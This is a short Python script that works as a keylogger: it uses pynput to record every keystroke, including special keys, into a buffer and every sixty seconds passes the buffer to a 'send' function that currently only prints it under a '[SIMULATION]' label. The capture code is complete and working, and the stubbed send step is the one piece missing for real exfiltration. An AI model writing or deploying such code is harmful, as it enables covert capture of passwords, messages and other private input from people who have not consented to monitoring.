from pynput import keyboard
import time

log = ""

def on_press(key):
    global log
    try:
        log += str(key.char)
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        else:
            log += f" [{str(key)}] "

def send_log():
    global log
    if log:
        print(f"[SIMULATION] Sending: {log}")
        log = ""

def start_monitor():
    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    while True:
        time.sleep(60)
        send_log()

if __name__ == "__main__":
    start_monitor()
